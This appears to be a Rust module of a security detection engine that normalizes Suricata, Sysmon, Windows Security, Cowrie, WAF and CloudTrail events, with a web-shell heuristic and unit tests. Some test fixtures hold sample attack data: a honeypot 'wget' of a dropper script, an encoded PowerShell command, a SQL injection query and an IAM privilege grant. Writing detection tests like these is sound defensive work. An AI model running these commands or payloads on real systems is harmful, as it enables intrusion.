use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};

/// Mức độ nghiêm trọng chuẩn hóa đa nguồn (OCSF Severity).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "UPPERCASE")]
pub enum Severity {
    Critical,
    High,
    Medium,
    Low,
    Info,
}

/// Sự kiện cảnh báo mạng từ Suricata 7 (`eve.json`).
/// Chú ý `Option<u16>`: Các gói ICMP/ARP không có port -> Rust ép xử lý `None` an toàn ngay lúc biên dịch!
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SuricataAlert {
    pub flow_id: u64,
    pub src_ip: String,
    pub src_port: Option<u16>,
    pub dest_ip: String,
    pub dest_port: Option<u16>,
    pub proto: String,
    pub signature_id: u64,
    pub signature: String,
    pub http_status: Option<u16>,
    pub payload_printable: Option<String>,
    #[serde(default)]
    pub http_url: Option<String>,
    #[serde(default)]
    pub http_user_agent: Option<String>,
}

/// Sự kiện Endpoint từ Windows Sysmon Event ID 1 (Process Creation).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SysmonProcessCreate {
    pub host: String,
    pub parent_image: String,
    pub image: String,
    pub command_line: String,
    pub user: String,
}

impl SysmonProcessCreate {
    /// Kiểm tra dấu hiệu WebShell: Tiến trình Web Server sinh shell bất thường (VD: `w3wp.exe -> powershell.exe`).
    ///
    /// **Bài tập Rust đầu tay của bạn trong VS Code:**
    /// Hãy thay dòng `todo!(...)` bằng logic kiểm tra:
    /// 1. Tạo `let parent = self.parent_image.to_lowercase();` và `let child = self.image.to_lowercase();`
    /// 2. Kiểm tra `parent` có chứa `"w3wp.exe"` hoặc `"nginx"` (`.contains(...)`)
    /// 3. VÀ `child` có chứa `"powershell.exe"` hoặc `"cmd.exe"`
    pub fn is_suspicious_webserver_spawn(&self) -> bool {
        let parent = self.parent_image.to_lowercase();
        let child = self.image.to_lowercase();
        let is_web_parent = parent.contains("w3wp.exe") || parent.contains("nginx");
        let is_shell_child = child.contains("powershell.exe") || child.contains("cmd.exe");
        is_web_parent && is_shell_child
    }
}

/// Sự kiện Endpoint từ Windows Sysmon Event ID 3 (Network Connection).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SysmonNetworkConnect {
    pub host: String,
    pub image: String,
    pub src_ip: String,
    pub dest_ip: String,
    pub dest_port: u16,
    pub proto: String,
}

/// Sự kiện Windows Security Event Log (Event ID 4624, 4625 Brute Force, 4688 Process).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WindowsSecurityEvent {
    pub host: String,
    pub event_id: u32,
    pub target_user: String,
    pub src_ip: Option<String>,
    pub logon_type: Option<u8>,
}

/// Sự kiện bẫy ngọt Cowrie SSH/Telnet Honeypot (Zero-False-Positive Deception Telemetry).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CowrieEvent {
    pub host: String,
    pub src_ip: String,
    pub eventid: String,
    pub session: String,
    #[serde(default)]
    pub username: Option<String>,
    #[serde(default)]
    pub input: Option<String>,
}

/// Sự kiện Edge WAF Nginx Reverse Proxy (bảo vệ phía trước OWASP Juice Shop).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WafEvent {
    pub host: String,
    pub src_ip: String,
    pub method: String,
    pub uri: String,
    pub status: u16,
    #[serde(default)]
    pub user_agent: Option<String>,
    #[serde(default)]
    pub blocked_by_waf: bool,
}

/// Sự kiện kiểm toán quản trị AWS CloudTrail (IAM, S3, KMS, Security Hub).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AwsCloudTrailEvent {
    pub aws_region: String,
    pub event_source: String,
    pub event_name: String,
    pub source_ip_address: String,
    pub user_type: String,
    pub user_identity_arn: String,
    #[serde(default)]
    pub error_code: Option<String>,
    #[serde(default)]
    pub request_parameters_summary: Option<String>,
}

/// Tagged Enum chuẩn OCSF: Cho phép 1 đường ống xử lý thống nhất nhiều nguồn Telemetry khác nhau.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(tag = "source_type", content = "data")]
pub enum TelemetryPayload {
    SuricataNetwork(SuricataAlert),
    WindowsSysmonProcess(SysmonProcessCreate),
    WindowsSysmonNetwork(SysmonNetworkConnect),
    WindowsSecurity(WindowsSecurityEvent),
    CowrieHoneypot(CowrieEvent),
    WafNginxEvent(WafEvent),
    AwsCloudTrail(AwsCloudTrailEvent),
}

/// Sự kiện an ninh đã chuẩn hóa dùng chung xuyên suốt toàn bộ Engine.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct NormalizedSecurityEvent {
    pub event_id: String,
    pub timestamp: DateTime<Utc>,
    pub host: String,
    pub severity: Severity,
    pub payload: TelemetryPayload,
    /// MITRE ATT&CK technique ID do SIEM gửi kèm (Wazuh `rule.mitre.id`), có thể là ID cũ.
    /// Được chuẩn hóa sang ATT&CK hiện hành ở tầng ingest trước khi đánh giá PIR.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub siem_mitre_ids: Vec<String>,
}

impl NormalizedSecurityEvent {
    /// Trả về tham chiếu `&str` tới tên/IP host (Zero-Copy Borrowing, không clone chuỗi).
    pub fn host_key(&self) -> &str {
        &self.host
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_suricata_icmp_without_ports() {
        // Suricata thật bắn cảnh báo ICMP không có src_port/dest_port -> Option::None xử lý gọn gàng
        let json_raw = r#"{
            "event_id": "evt-icmp-01",
            "timestamp": "2026-11-27T14:00:00Z",
            "host": "10.0.1.15",
            "severity": "MEDIUM",
            "payload": {
                "source_type": "SuricataNetwork",
                "data": {
                    "flow_id": 9901,
                    "src_ip": "198.51.100.45",
                    "src_port": null,
                    "dest_ip": "10.0.1.15",
                    "dest_port": null,
                    "proto": "ICMP",
                    "signature_id": 2100366,
                    "signature": "GPL ICMP_INFO PING *NIX",
                    "http_status": null,
                    "payload_printable": null
                }
            }
        }"#;

        let event: NormalizedSecurityEvent =
            serde_json::from_str(json_raw).expect("Phải parse được JSON Suricata ICMP thiếu port");

        match event.payload {
            TelemetryPayload::SuricataNetwork(alert) => {
                assert_eq!(alert.proto, "ICMP");
                assert!(alert.src_port.is_none());
                assert!(alert.dest_port.is_none());
            }
            _ => panic!("Sai nhánh enum TelemetryPayload"),
        }
    }

    #[test]
    fn test_sysmon_webshell_spawn_detection() {
        let webshell = SysmonProcessCreate {
            host: "WEB-PROD-01".to_string(),
            parent_image: r"C:\Windows\System32\inetsrv\w3wp.exe".to_string(),
            image: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".to_string(),
            command_line: "powershell.exe -enc SQBuAHYAbwBrAGUA".to_string(),
            user: r"IIS APPPOOL\DefaultAppPool".to_string(),
        };
        let benign = SysmonProcessCreate {
            host: "WS-STAFF-02".to_string(),
            parent_image: r"C:\Windows\explorer.exe".to_string(),
            image: r"C:\Windows\System32\notepad.exe".to_string(),
            command_line: "notepad.exe notes.txt".to_string(),
            user: r"CORP\analyst".to_string(),
        };

        assert!(webshell.is_suspicious_webserver_spawn());
        assert!(!benign.is_suspicious_webserver_spawn());
    }

    #[test]
    fn test_parse_windows_security_4625_bruteforce() {
        let json_raw = r#"{
            "event_id": "evt-winsec-4625",
            "timestamp": "2026-11-28T10:15:00Z",
            "host": "DC-CORP-01",
            "severity": "HIGH",
            "payload": {
                "source_type": "WindowsSecurity",
                "data": {
                    "host": "DC-CORP-01",
                    "event_id": 4625,
                    "target_user": "administrator",
                    "src_ip": "185.220.101.5",
                    "logon_type": 3
                }
            }
        }"#;

        let event: NormalizedSecurityEvent =
            serde_json::from_str(json_raw).expect("Phải parse được Windows Security Event 4625");
        assert_eq!(event.host_key(), "DC-CORP-01");

        match event.payload {
            TelemetryPayload::WindowsSecurity(win_evt) => {
                assert_eq!(win_evt.event_id, 4625);
                assert_eq!(win_evt.target_user, "administrator");
                assert_eq!(win_evt.logon_type, Some(3));
            }
            _ => panic!("Sai nhánh enum TelemetryPayload"),
        }
    }

    #[test]
    fn test_parse_cowrie_honeypot_and_waf_nginx_ocsf() {
        let cowrie_json = r#"{
            "event_id": "evt-cowrie-01",
            "timestamp": "2026-11-30T11:00:00Z",
            "host": "COWRIE-HONEYPOT-01",
            "severity": "CRITICAL",
            "payload": {
                "source_type": "CowrieHoneypot",
                "data": {
                    "host": "COWRIE-HONEYPOT-01",
                    "src_ip": "172.28.0.99",
                    "eventid": "cowrie.command.input",
                    "session": "sess-9a8b",
                    "username": "root",
                    "input": "wget http://172.28.0.99/dropper.sh"
                }
            }
        }"#;

        let waf_json = r#"{
            "event_id": "evt-waf-01",
            "timestamp": "2026-11-30T11:00:05Z",
            "host": "EDGE-WAF-01",
            "severity": "HIGH",
            "payload": {
                "source_type": "WafNginxEvent",
                "data": {
                    "host": "EDGE-WAF-01",
                    "src_ip": "172.28.0.99",
                    "method": "GET",
                    "uri": "/rest/products/search?q=UNION%20SELECT%201",
                    "status": 200,
                    "user_agent": "sqlmap/1.8",
                    "blocked_by_waf": false
                }
            }
        }"#;

        let c_evt: NormalizedSecurityEvent = serde_json::from_str(cowrie_json).unwrap();
        assert!(matches!(c_evt.payload, TelemetryPayload::CowrieHoneypot(_)));

        let w_evt: NormalizedSecurityEvent = serde_json::from_str(waf_json).unwrap();
        assert!(matches!(w_evt.payload, TelemetryPayload::WafNginxEvent(_)));
    }

    #[test]
    fn test_parse_aws_cloudtrail_iam_event() {
        let ct_json = r#"{
            "event_id": "evt-aws-ct-01",
            "timestamp": "2026-11-30T15:00:00Z",
            "host": "aws-ap-southeast-1",
            "severity": "CRITICAL",
            "payload": {
                "source_type": "AwsCloudTrail",
                "data": {
                    "aws_region": "ap-southeast-1",
                    "event_source": "iam.amazonaws.com",
                    "event_name": "AttachUserPolicy",
                    "source_ip_address": "198.51.100.77",
                    "user_type": "IAMUser",
                    "user_identity_arn": "arn:aws:iam::123456789012:user/dev-intern",
                    "error_code": null,
                    "request_parameters_summary": "policyArn=arn:aws:iam::aws:policy/AdministratorAccess"
                }
            }
        }"#;

        let evt: NormalizedSecurityEvent = serde_json::from_str(ct_json).unwrap();
        match evt.payload {
            TelemetryPayload::AwsCloudTrail(ct) => {
                assert_eq!(ct.event_source, "iam.amazonaws.com");
                assert_eq!(ct.event_name, "AttachUserPolicy");
                assert_eq!(ct.aws_region, "ap-southeast-1");
            }
            _ => panic!("Sai nhánh enum TelemetryPayload"),
        }
    }
}
